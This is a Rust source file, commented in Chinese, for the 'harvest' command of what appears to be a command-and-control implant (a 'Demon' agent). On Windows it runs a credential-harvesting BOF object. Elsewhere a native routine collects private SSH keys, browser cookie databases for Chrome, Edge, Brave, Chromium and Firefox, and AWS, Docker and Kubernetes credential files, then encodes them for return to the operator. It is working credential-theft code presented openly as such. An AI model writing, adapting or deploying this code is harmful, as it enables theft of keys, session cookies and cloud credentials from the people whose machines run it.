//! Credential harvesting handler.
//!
//! Windows 构建只走内联执行；原生采集实现仅非 Windows 构建与单测使用，
//! 不编进 Windows 非测试构建。

#[cfg(any(not(windows), test))]
use std::path::{Path, PathBuf};

use red_cell_common::demon::DemonCommand;
use tracing::{debug, warn};

use super::chunk_bof::run_once;
use super::{DispatchResult, Response, error_output_response};
#[cfg(any(not(windows), test))]
use super::{write_bytes_le, write_u32_le};

// ─── COMMAND_HARVEST (2580) ────────────────────────────────────────────────

#[derive(Debug, Clone, PartialEq, Eq)]
#[cfg(any(not(windows), test))]
pub(super) struct HarvestEntry {
    pub(super) kind: String,
    pub(super) path: String,
    pub(super) data: Vec<u8>,
}

#[derive(Debug, Clone)]
#[cfg(any(not(windows), test))]
pub(super) struct HarvestRoots {
    pub(super) user_profile: PathBuf,
    pub(super) app_data: Option<PathBuf>,
    pub(super) local_app_data: Option<PathBuf>,
}

/// 2580 凭据采集 BOF 的 COFF 目标文件，编译自 `bofs/harvest/harvest.c`。
///
/// 仅测试构建直接读取 `.o` 校验 COFF 头；生产构建从 master 下发的资产缓存取。
#[cfg(test)]
static HARVEST_BOF_OBJECT: std::sync::LazyLock<Vec<u8>> =
    std::sync::LazyLock::new(|| include_bytes!("../../bofs/harvest/harvest.o").to_vec());

/// 处理一条 `CommandHarvest`（2580）任务。
///
/// Harvest 没有入参：请求正文一律忽略，参数保留只为和其它 handler 的路由
/// 签名一致（`mod.rs` 统一传 `&package.payload`）。
///
/// 优先走 BOF（`bofs/harvest/harvest.c`）：枚举与读文件搬进可替换的 `.o`，
/// 结果经 `SlEmitChunk` 以 2580 为分片种类回传，core 侧重组后直接进原生
/// 2580 解码器。加载器不可用、BOF 异常或零分片时回落原生实现，行为不变。
pub(super) fn handle_harvest(payload: &[u8], request_id: u32, memory_alloc: u32) -> DispatchResult {
    debug!(payload_bytes = payload.len(), "CommandHarvest: 收到凭据采集请求");

    #[cfg(windows)]
    {
        run_harvest_bof(request_id, memory_alloc)
    }

    #[cfg(not(windows))]
    {
        let _ = request_id;
        let entries = collect_credentials();
        harvest_dispatch_result(entries)
    }
}

/// 用 BOF 跑一次凭据采集。
///
/// 失败（加载器缺失、符号没解析、异常、零分片）直接返回错误，不再回落原生实现。
#[cfg(windows)]
fn run_harvest_bof(request_id: u32, memory_alloc: u32) -> DispatchResult {
    // Harvest 无入参，给空 slice；BOF 侧 `go(args, len)` 明确忽略两者。
    let object = match super::asset::object("harvest") {
        Ok(object) => object,
        Err(message) => {
            warn!(%message, "Harvest: BOF asset unavailable");
            return error_output_response(&format!("Harvest: BOF asset unavailable: {message}"));
        }
    };
    match run_once(&object, &[], request_id, memory_alloc) {
        Ok(chunks) => DispatchResult::MultiRespond(
            chunks
                .into_iter()
                .map(|chunk| Response::new(DemonCommand::CommandInlineExecute, chunk))
                .collect(),
        ),
        Err(message) => {
            warn!(%message, "CommandHarvest: 内联执行失败");
            error_output_response(&format!("CommandHarvest: 内联执行失败：{message}"))
        }
    }
}

#[cfg(any(not(windows), test))]
pub(super) fn harvest_dispatch_result(entries: Vec<HarvestEntry>) -> DispatchResult {
    match encode_harvest_entries(&entries) {
        Ok(payload) => {
            DispatchResult::Respond(Response::new(DemonCommand::CommandHarvest, payload))
        }
        Err(message) => error_output_response(&message),
    }
}

#[cfg(not(windows))]
fn collect_credentials() -> Vec<HarvestEntry> {
    let Some(roots) = current_harvest_roots() else {
        return Vec::new();
    };
    collect_credentials_for_roots(&roots)
}

#[cfg(not(windows))]
fn current_harvest_roots() -> Option<HarvestRoots> {
    let user_profile =
        std::env::var_os("USERPROFILE").or_else(|| std::env::var_os("HOME")).map(PathBuf::from)?;
    Some(HarvestRoots {
        user_profile,
        app_data: std::env::var_os("APPDATA").map(PathBuf::from),
        local_app_data: std::env::var_os("LOCALAPPDATA").map(PathBuf::from),
    })
}

#[cfg(any(not(windows), test))]
pub(super) fn collect_credentials_for_roots(roots: &HarvestRoots) -> Vec<HarvestEntry> {
    let mut entries = Vec::new();
    collect_ssh_keys(&roots.user_profile, &mut entries);
    collect_browser_cookies(roots, &mut entries);
    collect_known_credential_files(&roots.user_profile, &mut entries);
    entries
}

#[cfg(any(not(windows), test))]
fn collect_ssh_keys(user_profile: &Path, entries: &mut Vec<HarvestEntry>) {
    let ssh_dir = user_profile.join(".ssh");
    let read_dir = match std::fs::read_dir(&ssh_dir) {
        Ok(read_dir) => read_dir,
        Err(_) => return,
    };

    for entry in read_dir.flatten() {
        let path = entry.path();
        let Ok(metadata) = entry.metadata() else {
            continue;
        };
        if !metadata.is_file() {
            continue;
        }
        let Ok(data) = std::fs::read(&path) else {
            continue;
        };
        if data.is_empty() || !is_private_key_bytes(&data) {
            continue;
        }
        entries.push(HarvestEntry {
            kind: "ssh_key".to_owned(),
            path: path.display().to_string(),
            data,
        });
    }
}

#[cfg(any(not(windows), test))]
fn is_private_key_bytes(data: &[u8]) -> bool {
    if data.starts_with(b"openssh-key-v1\x00") {
        return true;
    }

    if data.starts_with(b"-----BEGIN") {
        let header_end = data.iter().position(|&b| b == b'\n').unwrap_or(data.len());
        let header = &data[..header_end];
        if !header.windows(b"PUBLIC KEY".len()).any(|window| window == b"PUBLIC KEY") {
            return true;
        }
    }

    false
}

#[cfg(any(not(windows), test))]
fn collect_browser_cookies(roots: &HarvestRoots, entries: &mut Vec<HarvestEntry>) {
    if let Some(local_app_data) = &roots.local_app_data {
        for relative_path in [
            Path::new("Google/Chrome/User Data/Default/Network/Cookies"),
            Path::new("Google/Chrome/User Data/Default/Cookies"),
            Path::new("Microsoft/Edge/User Data/Default/Network/Cookies"),
            Path::new("Microsoft/Edge/User Data/Default/Cookies"),
            Path::new("Chromium/User Data/Default/Network/Cookies"),
            Path::new("Chromium/User Data/Default/Cookies"),
            Path::new("BraveSoftware/Brave-Browser/User Data/Default/Network/Cookies"),
            Path::new("BraveSoftware/Brave-Browser/User Data/Default/Cookies"),
        ] {
            maybe_push_file(entries, "cookie_db", &local_app_data.join(relative_path));
        }
    }

    if let Some(app_data) = &roots.app_data {
        let firefox_profiles = app_data.join("Mozilla/Firefox/Profiles");
        if let Ok(profiles) = std::fs::read_dir(&firefox_profiles) {
            for profile in profiles.flatten() {
                maybe_push_file(entries, "cookie_db", &profile.path().join("cookies.sqlite"));
            }
        }
    }
}

#[cfg(any(not(windows), test))]
fn collect_known_credential_files(user_profile: &Path, entries: &mut Vec<HarvestEntry>) {
    for (relative_path, kind) in [
        (Path::new(".aws/credentials"), "credentials"),
        (Path::new(".docker/config.json"), "credentials"),
        (Path::new(".kube/config"), "credentials"),
    ] {
        maybe_push_file(entries, kind, &user_profile.join(relative_path));
    }
}

#[cfg(any(not(windows), test))]
fn maybe_push_file(entries: &mut Vec<HarvestEntry>, kind: &str, path: &Path) {
    let Ok(data) = std::fs::read(path) else {
        return;
    };
    if data.is_empty() {
        return;
    }
    entries.push(HarvestEntry { kind: kind.to_owned(), path: path.display().to_string(), data });
}

#[cfg(any(not(windows), test))]
fn encode_harvest_entries(entries: &[HarvestEntry]) -> Result<Vec<u8>, String> {
    let count =
        u32::try_from(entries.len()).map_err(|_| "harvest entry count overflow".to_owned())?;
    let mut payload = Vec::new();
    write_u32_le(&mut payload, count);
    for entry in entries {
        write_bytes_le(&mut payload, entry.kind.as_bytes());
        write_bytes_le(&mut payload, entry.path.as_bytes());
        write_bytes_le(&mut payload, &entry.data);
    }
    Ok(payload)
}

// ─── BOF 结构测试 ─────────────────────────────────────────────────────────────

#[cfg(all(test, windows))]
mod bof_tests {
    use super::HARVEST_BOF_OBJECT;

    /// COFF 头：机种必须是 x86-64（0x8664），节数不能为 0。
    ///
    /// 防的是误提交 ELF / PE 可执行文件或空文件；重新生成请用
    /// `bofs/build-bof.ps1`。
    #[test]
    fn harvest_bof_is_x64_coff() {
        assert!(HARVEST_BOF_OBJECT.len() > 20, "BOF 目标文件过短");
        let machine = u16::from_le_bytes([HARVEST_BOF_OBJECT[0], HARVEST_BOF_OBJECT[1]]);
        let sections = u16::from_le_bytes([HARVEST_BOF_OBJECT[2], HARVEST_BOF_OBJECT[3]]);
        assert_eq!(machine, 0x8664, "BOF 必须是 x86-64 COFF");
        assert!(sections > 0, "BOF 至少要有一个节");
    }
}
